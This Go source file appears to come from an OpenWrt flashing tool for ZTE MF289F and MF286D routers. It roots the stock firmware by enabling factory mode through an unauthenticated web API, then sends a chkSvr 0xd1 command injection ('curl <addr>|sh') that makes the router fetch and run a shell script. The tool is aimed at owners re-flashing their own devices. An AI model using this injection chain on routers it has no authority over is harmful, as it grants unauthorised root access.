// Package stockroot implements the shared ZTE chkSvr root transport.
// When chkSvr (TCP 3535) is not yet running, it enables factory mode via the
// unauthenticated stock HTTP API, then uses the 0xd1 shell injection only to
// download a temporary command script. Command output returns over a short-lived,
// source-restricted HTTP listener. No files or services are installed persistently.
package stockroot

import (
	"bytes"
	"context"
	"crypto/md5"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"hash"
	"io"
	"net"
	"net/http"
	"net/url"
	"os"
	"regexp"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"github.com/synistr/zte-openwrt-flasher/flasher/internal/device"
	"github.com/synistr/zte-openwrt-flasher/flasher/internal/transport"
)

const (
	DefaultRouterIP         = "192.168.0.1"
	DefaultChkSvrPort       = 3535
	DefaultHTTPPort         = 80
	SupportedFirmware       = "CR_VDFDEMF289FV1.0.0B08"
	SupportedMF286DFirmware = "Nordic_MF286D_B14"
	MF286DModemWikiURL      = "https://openwrt.org/toh/zte/mf286d#internal_modem"
	chkRequestSize          = 2049
	chkResponseSize         = 1025
	chkCommandBufferLen     = 79
	resultTailSize          = 128
)

var (
	// Sentinel errors classifying where a stock root probe failed.
	ErrFactoryMode  = errors.New("factory mode could not be enabled")
	ErrChkSvrClosed = errors.New("chkSvr did not start")
	ErrNoCallback   = errors.New("router did not call back")
	ErrAccessDenied = errors.New("root access denied")

	errWebAPI       = errors.New("stock web API")
	factoryModeWait = 6 * time.Second
)

// IsVerifiedFirmware reports whether a stock cr_version has an exact supported
// installation profile. Other builds are not blocked here; callers warn and let
// the user choose to continue while MTD/UBI/FIT guards still apply.
func IsVerifiedFirmware(firmware string) bool {
	_, ok := device.ByStockFirmware(firmware)
	return ok
}

// IsMF286DNordicB14 reports whether firmware matches the MF286D Nordic B14
// stock build whose internal modem firmware has a known QMI issue under OpenWrt.
func IsMF286DNordicB14(firmware string) bool {
	return strings.TrimSpace(firmware) == SupportedMF286DFirmware
}

// Config selects the stock router and the PC address reachable from its LAN.
type Config struct {
	RouterIP       string
	LocalIP        string
	ChkSvrPort     int
	HTTPPort       int
	CommandTimeout time.Duration
}

// Executor is the stock root command transport plus its read-only target probe.
type Executor interface {
	transport.Runner
	Probe(ctx context.Context) (*ProbeReport, error)
}

// ProbeReport describes a verified live chkSvr root connection.
type ProbeReport struct {
	DeviceID         string `json:"device_id,omitempty"`
	RouterIP         string `json:"router_ip"`
	Firmware         string `json:"firmware"`
	VerifiedFirmware bool   `json:"verified_firmware"`
	Identity         string `json:"identity"`
	Root             bool   `json:"root"`
	Transport        string `json:"transport"`
	CheckedAt        string `json:"checked_at"`
}

// Client implements transport.Runner and transport.Uploader over chkSvr TCP 3535.
type Client struct {
	cfg Config
	mu  sync.Mutex
}

// NewClient creates a direct LAN chkSvr client with conservative defaults.
func NewClient(cfg Config) *Client {
	if strings.TrimSpace(cfg.RouterIP) == "" {
		cfg.RouterIP = DefaultRouterIP
	}
	cfg.RouterIP = strings.TrimSpace(cfg.RouterIP)
	cfg.LocalIP = strings.TrimSpace(cfg.LocalIP)
	if cfg.ChkSvrPort <= 0 {
		cfg.ChkSvrPort = DefaultChkSvrPort
	}
	if cfg.HTTPPort <= 0 {
		cfg.HTTPPort = DefaultHTTPPort
	}
	if cfg.CommandTimeout <= 0 {
		cfg.CommandTimeout = 30 * time.Minute
	}
	return &Client{cfg: cfg}
}

// Mode identifies this transport in backup manifests and diagnostics.
func (c *Client) Mode() string { return "chksvr-root" }

// Probe reads cr_version via read-only 0xe6 and verifies uid 0 via 0xd1.
// Untested firmware strings are reported via VerifiedFirmware=false instead of
// being hard-blocked so users can attempt other MF289F/ZTE builds safely.
func (c *Client) Probe(ctx context.Context) (*ProbeReport, error) {
	firmware, err := c.ReadParameter(ctx, "cr_version")
	if err != nil {
		return nil, fmt.Errorf("read stock firmware version: %w", err)
	}
	res, err := c.Run(ctx, "id")
	if err != nil {
		return nil, fmt.Errorf("run root identity check: %w", err)
	}
	identity := strings.TrimSpace(res.Stdout)
	if res.ExitCode != 0 || !strings.Contains(identity, "uid=0(") {
		return nil, fmt.Errorf("%w: chkSvr command did not return uid 0 (exit %d): %s", ErrAccessDenied, res.ExitCode, identity)
	}
	profile, profileOK := device.ByStockFirmware(firmware)
	report := &ProbeReport{
		RouterIP:         c.cfg.RouterIP,
		Firmware:         firmware,
		VerifiedFirmware: IsVerifiedFirmware(firmware),
		Identity:         identity,
		Root:             true,
		Transport:        c.Mode(),
		CheckedAt:        time.Now().UTC().Format(time.RFC3339),
	}
	if profileOK {
		report.DeviceID = profile.ID
	}
	return report, nil
}

// ReadParameter uses the read-only 0xe6 chkSvr parameter request.
func (c *Client) ReadParameter(ctx context.Context, name string) (string, error) {
	if name == "" || len(name) > 127 || strings.ContainsRune(name, 0) {
		return "", errors.New("invalid chkSvr parameter name")
	}
	c.mu.Lock()
	defer c.mu.Unlock()
	reqCtx, cancel := context.WithTimeout(ctx, 20*time.Second)
	defer cancel()
	resp, err := c.request(reqCtx, 0xe6, []byte(name))
	if err != nil {
		return "", err
	}
	if resp[0] != 0xe6 {
		return "", fmt.Errorf("unexpected chkSvr response opcode 0x%02x", resp[0])
	}
	if got := cString(resp[0x01:0x81]); got != name {
		return "", fmt.Errorf("chkSvr parameter mismatch: got %q, expected %q", got, name)
	}
	return cString(resp[0x81:0x101]), nil
}

func cString(b []byte) string {
	if i := bytes.IndexByte(b, 0); i >= 0 {
		b = b[:i]
	}
	return string(b)
}

func md5Hex(s string) string {
	sum := md5.Sum([]byte(s))
	return hex.EncodeToString(sum[:])
}

func (c *Client) httpBaseURL() string {
	if c.cfg.HTTPPort == DefaultHTTPPort {
		return "http://" + c.cfg.RouterIP
	}
	return "http://" + net.JoinHostPort(c.cfg.RouterIP, strconv.Itoa(c.cfg.HTTPPort))
}

func (c *Client) goformGet(ctx context.Context, httpClient *http.Client, cmd string) (string, error) {
	u := c.httpBaseURL() + "/goform/goform_get_cmd_process?isTest=false&cmd=" + url.QueryEscape(cmd)
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, u, nil)
	if err != nil {
		return "", err
	}
	req.Header.Set("Referer", c.httpBaseURL()+"/index.html")
	resp, err := httpClient.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(io.LimitReader(resp.Body, 64*1024))
	if err != nil {
		return "", err
	}
	if resp.StatusCode != http.StatusOK {
		return "", fmt.Errorf("%w: HTTP %d reading %s", errWebAPI, resp.StatusCode, cmd)
	}
	var payload map[string]string
	if err := json.Unmarshal(body, &payload); err != nil {
		return "", fmt.Errorf("%w: decode %s JSON response: %v", errWebAPI, cmd, err)
	}
	val := strings.TrimSpace(payload[cmd])
	if val == "" {
		return "", fmt.Errorf("%w: missing %s in stock web API response", errWebAPI, cmd)
	}
	return val, nil
}

// ReadWebFirmware reads the firmware version through the router's normal web
// status API, the same unauthenticated request its own web page makes. It is
// used to name the firmware in a report when the root check fails.
func (c *Client) ReadWebFirmware(ctx context.Context) (string, error) {
	httpCtx, cancel := context.WithTimeout(ctx, 5*time.Second)
	defer cancel()
	httpClient := &http.Client{Transport: &http.Transport{Proxy: nil, DisableKeepAlives: true}}
	return c.goformGet(httpCtx, httpClient, "cr_version")
}

// EnableFactoryMode activates chkSvr (TCP 3535) via the unauthenticated stock
// goahead CHANGE_MODE HTTP API on a router still in normal mode (fac_mode=0).
func (c *Client) EnableFactoryMode(ctx context.Context) error {
	httpCtx, cancel := context.WithTimeout(ctx, 10*time.Second)
	defer cancel()

	httpClient := &http.Client{
		Transport: &http.Transport{
			Proxy: nil,
			DialContext: (&net.Dialer{
				Timeout: 5 * time.Second,
			}).DialContext,
			DisableKeepAlives: true,
		},
	}

	wrapGet := func(step string, err error) error {
		if errors.Is(err, errWebAPI) {
			return fmt.Errorf("%w: %s: %v", ErrFactoryMode, step, err)
		}
		return fmt.Errorf("%s: %w", step, err)
	}
	waInner, err := c.goformGet(httpCtx, httpClient, "wa_inner_version")
	if err != nil {
		return wrapGet("read wa_inner_version", err)
	}
	crVersion, err := c.goformGet(httpCtx, httpClient, "cr_version")
	if err != nil {
		return wrapGet("read cr_version", err)
	}
	rd, err := c.goformGet(httpCtx, httpClient, "RD")
	if err != nil {
		return wrapGet("read RD token", err)
	}

	ad := md5Hex(md5Hex(waInner+crVersion) + rd)
	formBody := "isTest=false&goformId=CHANGE_MODE&change_mode=1&AD=" + url.QueryEscape(ad)
	u := c.httpBaseURL() + "/goform/goform_set_cmd_process"
	req, err := http.NewRequestWithContext(httpCtx, http.MethodPost, u, strings.NewReader(formBody))
	if err != nil {
		return err
	}
	req.Header.Set("Referer", c.httpBaseURL()+"/index.html")
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")

	resp, err := httpClient.Do(req)
	if err != nil {
		return fmt.Errorf("POST CHANGE_MODE: %w", err)
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(io.LimitReader(resp.Body, 64*1024))
	if err != nil {
		return fmt.Errorf("read CHANGE_MODE response: %w", err)
	}
	if resp.StatusCode != http.StatusOK {
		return fmt.Errorf("%w: CHANGE_MODE returned HTTP %d", ErrFactoryMode, resp.StatusCode)
	}
	var res map[string]string
	if err := json.Unmarshal(body, &res); err != nil {
		return fmt.Errorf("%w: decode CHANGE_MODE response: %v", ErrFactoryMode, err)
	}
	if res["result"] != "success" {
		return fmt.Errorf("%w: CHANGE_MODE returned result %q", ErrFactoryMode, res["result"])
	}
	return nil
}

func (c *Client) dialChkSvr(ctx context.Context) (net.Conn, error) {
	addr := net.JoinHostPort(c.cfg.RouterIP, strconv.Itoa(c.cfg.ChkSvrPort))
	d := net.Dialer{Timeout: 5 * time.Second}
	conn, err := d.DialContext(ctx, "tcp4", addr)
	if err == nil {
		return conn, nil
	}
	if ctx.Err() != nil {
		return nil, fmt.Errorf("connect chkSvr %s: %w", addr, err)
	}
	enableErr := c.EnableFactoryMode(ctx)
	if enableErr != nil {
		if errors.Is(enableErr, ErrFactoryMode) {
			return nil, fmt.Errorf("%w (chkSvr %s: %v)", enableErr, addr, err)
		}
		return nil, fmt.Errorf("connect chkSvr %s: %w (auto-enable factory mode failed: %v)", addr, err, enableErr)
	}
	waitDeadline := time.Now().Add(factoryModeWait)
	for {
		conn, lastErr := d.DialContext(ctx, "tcp4", addr)
		if lastErr == nil {
			return conn, nil
		}
		if ctx.Err() != nil {
			return nil, fmt.Errorf("factory mode enabled, waiting for chkSvr %s: %w", addr, ctx.Err())
		}
		if time.Now().After(waitDeadline) {
			return nil, fmt.Errorf("%w on %s after enabling factory mode: %v", ErrChkSvrClosed, addr, lastErr)
		}
		select {
		case <-ctx.Done():
			return nil, ctx.Err()
		case <-time.After(250 * time.Millisecond):
		}
	}
}

// request sends the exact 2049-byte chkSvr frame and reads its 1025-byte response.
func (c *Client) request(ctx context.Context, opcode byte, payload []byte) ([]byte, error) {
	if len(payload)+2 > chkRequestSize {
		return nil, errors.New("chkSvr payload exceeds request frame")
	}
	frame := make([]byte, chkRequestSize)
	frame[0] = opcode
	copy(frame[1:], payload)

	conn, err := c.dialChkSvr(ctx)
	if err != nil {
		return nil, err
	}
	defer conn.Close()

	deadline := time.Now().Add(c.cfg.CommandTimeout)
	if d, ok := ctx.Deadline(); ok {
		deadline = d
	}
	_ = conn.SetDeadline(deadline)
	watchDone := make(chan struct{})
	go func() {
		select {
		case <-ctx.Done():
			_ = conn.Close()
		case <-watchDone:
		}
	}()
	defer close(watchDone)

	if _, err := io.Copy(conn, bytes.NewReader(frame)); err != nil {
		return nil, fmt.Errorf("write chkSvr request: %w", err)
	}
	resp := make([]byte, chkResponseSize)
	if _, err := io.ReadFull(conn, resp); err != nil {
		return nil, fmt.Errorf("read chkSvr response: %w", err)
	}
	return resp, nil
}

// Run executes one command as root and captures combined stdout/stderr.
func (c *Client) Run(ctx context.Context, command string) (*transport.ShellResult, error) {
	c.mu.Lock()
	defer c.mu.Unlock()
	var out bytes.Buffer
	res, err := c.runCommand(ctx, command, &out, true)
	if res != nil {
		res.Stdout = out.String()
	}
	return res, err
}

// Stream executes one command as root and streams binary-safe stdout to dst
// (suppressing stderr so diagnostics cannot corrupt binary payloads).
func (c *Client) Stream(ctx context.Context, command string, dst io.Writer) (*transport.ShellResult, error) {
	c.mu.Lock()
	defer c.mu.Unlock()
	return c.runCommand(ctx, command, dst, false)
}

// StreamCombined executes one command as root and streams combined stdout/stderr to dst.
func (c *Client) StreamCombined(ctx context.Context, command string, dst io.Writer) (*transport.ShellResult, error) {
	c.mu.Lock()
	defer c.mu.Unlock()
	return c.runCommand(ctx, command, dst, true)
}

type commandResult struct {
	res *transport.ShellResult
	err error
}

type callbackServer struct {
	ln         net.Listener
	srv        *http.Server
	routerIP   net.IP
	token      string
	script     []byte
	dst        io.Writer
	md5        hash.Hash
	sha256     hash.Hash
	tail       []byte
	written    int64
	getSeen    atomic.Int32
	putSeen    atomic.Int32
	resultCh   chan commandResult
	resultOnce sync.Once
	marker     *regexp.Regexp
}

func newCallbackServer(cfg Config, command, token string, dst io.Writer, combineStderr bool) (*callbackServer, string, error) {
	localIP := cfg.LocalIP
	if localIP == "" {
		var err error
		localIP, err = transport.LocalIPForTarget(cfg.RouterIP)
		if err != nil {
			return nil, "", err
		}
	}
	if net.ParseIP(localIP) == nil || net.ParseIP(localIP).To4() == nil {
		return nil, "", fmt.Errorf("local callback address %q is not an IPv4 address", localIP)
	}
	routerIP := net.ParseIP(cfg.RouterIP)
	if routerIP == nil || routerIP.To4() == nil {
		return nil, "", fmt.Errorf("router address %q is not an IPv4 address", cfg.RouterIP)
	}
	ln, err := net.Listen("tcp4", net.JoinHostPort(localIP, "0"))
	if err != nil {
		return nil, "", fmt.Errorf("listen for router callback on %s:0: %w", localIP, err)
	}
	baseURL := "http://" + ln.Addr().String()
	cmdLine := "sh -c " + transport.ShellQuote(command) + " 2>/dev/null\n"
	groupEnd := "} | "
	if combineStderr {
		cmdLine = "sh -c " + transport.ShellQuote(command) + "\n"
		groupEnd = "} 2>&1 | "
	}
	script := "PATH=/sbin:/usr/sbin:/bin:/usr/bin; export PATH\n" +
		"{\n" +
		cmdLine +
		"rc=$?\n" +
		"printf '\\n" + token + "%d\\n' \"$rc\"\n" +
		groupEnd + "curl -fsSL -H " + transport.ShellQuote("X-MF289F-Token: "+token) +
		" -T- " + transport.ShellQuote(baseURL+"/result") + "\n"

	c := &callbackServer{
		ln:       ln,
		routerIP: routerIP,
		token:    token,
		script:   []byte(script),
		dst:      dst,
		md5:      md5.New(),
		sha256:   sha256.New(),
		resultCh: make(chan commandResult, 1),
		marker:   regexp.MustCompile(`\n` + token + `([0-9]{1,3})\n$`),
	}
	c.srv = &http.Server{Handler: c, ReadHeaderTimeout: 15 * time.Second}
	go func() { _ = c.srv.Serve(ln) }()
	return c, ln.Addr().String(), nil
}

func (c *callbackServer) close() {
	_ = c.srv.Close()
}

func (c *callbackServer) finish(res *transport.ShellResult, err error) {
	c.resultOnce.Do(func() {
		c.resultCh <- commandResult{res: res, err: err}
	})
}

func (c *callbackServer) validRemote(r *http.Request) bool {
	host, _, err := net.SplitHostPort(r.RemoteAddr)
	if err != nil {
		return false
	}
	ip := net.ParseIP(host)
	return ip != nil && ip.Equal(c.routerIP)
}

func (c *callbackServer) emit(p []byte) error {
	if len(p) == 0 {
		return nil
	}
	if _, err := c.dst.Write(p); err != nil {
		return err
	}
	_, _ = c.md5.Write(p)
	_, _ = c.sha256.Write(p)
	c.written += int64(len(p))
	return nil
}

func (c *callbackServer) receive(p []byte) error {
	combined := make([]byte, 0, len(c.tail)+len(p))
	combined = append(combined, c.tail...)
	combined = append(combined, p...)
	if len(combined) <= resultTailSize {
		c.tail = combined
		return nil
	}
	emitLen := len(combined) - resultTailSize
	if err := c.emit(combined[:emitLen]); err != nil {
		return err
	}
	c.tail = append(c.tail[:0], combined[emitLen:]...)
	return nil
}

func (c *callbackServer) finishOutput() (*transport.ShellResult, error) {
	match := c.marker.FindSubmatch(c.tail)
	if match == nil {
		return nil, errors.New("router command status trailer missing or damaged")
	}
	if err := c.emit(c.tail[:len(c.tail)-len(match[0])]); err != nil {
		return nil, err
	}
	rc, err := strconv.Atoi(string(match[1]))
	if err != nil || rc < 0 || rc > 255 {
		return nil, fmt.Errorf("invalid router command exit status %q", match[1])
	}
	return &transport.ShellResult{
		ExitCode: rc,
		Bytes:    c.written,
		MD5:      hex.EncodeToString(c.md5.Sum(nil)),
		SHA256:   hex.EncodeToString(c.sha256.Sum(nil)),
	}, nil
}

func (c *callbackServer) ServeHTTP(w http.ResponseWriter, r *http.Request) {
	if !c.validRemote(r) {
		http.Error(w, "forbidden", http.StatusForbidden)
		return
	}
	switch {
	case r.Method == http.MethodGet && r.URL.Path == "/":
		if !c.getSeen.CompareAndSwap(0, 1) {
			http.Error(w, "script already retrieved", http.StatusConflict)
			return
		}
		w.Header().Set("Content-Type", "text/plain; charset=utf-8")
		w.Header().Set("Cache-Control", "no-store")
		w.Header().Set("Content-Length", strconv.Itoa(len(c.script)))
		_, _ = w.Write(c.script)
	case r.Method == http.MethodPut && r.URL.Path == "/result":
		if !c.putSeen.CompareAndSwap(0, 1) {
			http.Error(w, "result already received", http.StatusConflict)
			return
		}
		if r.Header.Get("X-MF289F-Token") != c.token {
			http.Error(w, "invalid result token", http.StatusForbidden)
			return
		}
		buf := make([]byte, 256*1024)
		for {
			n, err := r.Body.Read(buf)
			if n > 0 {
				if recvErr := c.receive(buf[:n]); recvErr != nil {
					c.finish(nil, recvErr)
					http.Error(w, "local output write failed", http.StatusInternalServerError)
					return
				}
			}
			if errors.Is(err, io.EOF) {
				break
			}
			if err != nil {
				c.finish(nil, fmt.Errorf("read router result: %w", err))
				http.Error(w, "result stream failed", http.StatusBadRequest)
				return
			}
		}
		res, err := c.finishOutput()
		if err != nil {
			c.finish(nil, err)
			http.Error(w, "invalid result trailer", http.StatusBadRequest)
			return
		}
		c.finish(res, nil)
		w.WriteHeader(http.StatusOK)
	default:
		http.Error(w, "not found", http.StatusNotFound)
	}
}

func (c *Client) runCommand(ctx context.Context, command string, dst io.Writer, combineStderr bool) (*transport.ShellResult, error) {
	if strings.ContainsRune(command, 0) {
		return nil, errors.New("router command contains NUL byte")
	}
	if dst == nil {
		return nil, errors.New("router command output writer is nil")
	}
	if _, hasDeadline := ctx.Deadline(); !hasDeadline {
		var cancel context.CancelFunc
		ctx, cancel = context.WithTimeout(ctx, c.cfg.CommandTimeout)
		defer cancel()
	}
	start := time.Now()
	token, err := transport.RandomHex(16)
	if err != nil {
		return nil, err
	}
	callback, callbackAddr, err := newCallbackServer(c.cfg, command, token, dst, combineStderr)
	if err != nil {
		return nil, err
	}
	defer callback.close()

	// This is the exact live-verified DE B08 0xd1 injection primitive.
	payload := []byte("x;curl " + callbackAddr + "|sh;#")
	if len("dd if=/dev/mtd6 of=/var/dump.bin bs=")+len(payload) > chkCommandBufferLen {
		return nil, errors.New("exploit payload exceeds the 80-byte chkSvr command buffer")
	}
	resp, err := c.request(ctx, 0xd1, payload)
	if err != nil {
		return nil, err
	}
	if resp[0] != 0xd1 {
		return nil, fmt.Errorf("%w: unexpected chkSvr response opcode 0x%02x", ErrAccessDenied, resp[0])
	}
	if resp[1] != 0 {
		return nil, fmt.Errorf("%w: chkSvr command transport failed with status 0x%02x", ErrAccessDenied, resp[1])
	}

	select {
	case <-ctx.Done():
		if errors.Is(ctx.Err(), context.DeadlineExceeded) {
			return nil, fmt.Errorf("%w (blocked by firewall or patched 0xd1): %w", ErrNoCallback, ctx.Err())
		}
		return nil, ctx.Err()
	case result := <-callback.resultCh:
		if result.err != nil {
			return nil, result.err
		}
		result.res.Duration = time.Since(start)
		return result.res, nil
	}
}

// UploadBytes exposes data on a temporary LAN URL and lets the router fetch it.
func (c *Client) UploadBytes(ctx context.Context, data []byte, remotePath string) (int64, string, string, error) {
	m := md5.Sum(data)
	s := sha256.Sum256(data)
	md5Hex := hex.EncodeToString(m[:])
	shaHex := hex.EncodeToString(s[:])
	err := c.upload(ctx, remotePath, func(relay *transport.LANRelayServer) string {
		return relay.RegisterBytes("upload.bin", "application/octet-stream", data)
	})
	return int64(len(data)), md5Hex, shaHex, err
}

// UploadFile exposes a local file on a temporary LAN URL and lets the router fetch it.
func (c *Client) UploadFile(ctx context.Context, localPath, remotePath string, onProgress func(sent, total int64)) (int64, string, string, error) {
	f, err := os.Open(localPath)
	if err != nil {
		return 0, "", "", err
	}
	m := md5.New()
	s := sha256.New()
	total, err := io.Copy(io.MultiWriter(m, s), f)
	closeErr := f.Close()
	if err != nil {
		return 0, "", "", err
	}
	if closeErr != nil {
		return 0, "", "", closeErr
	}
	if onProgress != nil {
		onProgress(0, total)
	}
	err = c.upload(ctx, remotePath, func(relay *transport.LANRelayServer) string {
		return relay.RegisterFile("upload.bin", "application/octet-stream", localPath)
	})
	if err == nil && onProgress != nil {
		onProgress(total, total)
	}
	return total, hex.EncodeToString(m.Sum(nil)), hex.EncodeToString(s.Sum(nil)), err
}

func (c *Client) upload(ctx context.Context, remotePath string, register func(*transport.LANRelayServer) string) error {
	if remotePath == "" || strings.ContainsRune(remotePath, 0) {
		return errors.New("invalid remote upload path")
	}
	c.mu.Lock()
	defer c.mu.Unlock()
	relay, err := transport.NewLANRelayServer(c.cfg.LocalIP, c.cfg.RouterIP)
	if err != nil {
		return err
	}
	defer relay.Close()
	url := register(relay)
	tmpPath := remotePath + ".zte2wrt-upload"
	cmd := "curl -fsSL -o " + transport.ShellQuote(tmpPath) + " " + transport.ShellQuote(url) +
		" && mv " + transport.ShellQuote(tmpPath) + " " + transport.ShellQuote(remotePath)
	res, err := c.runCommand(ctx, cmd, io.Discard, true)
	if err != nil {
		return err
	}
	if res.ExitCode != 0 {
		return fmt.Errorf("router upload exited with status %d", res.ExitCode)
	}
	return nil
}
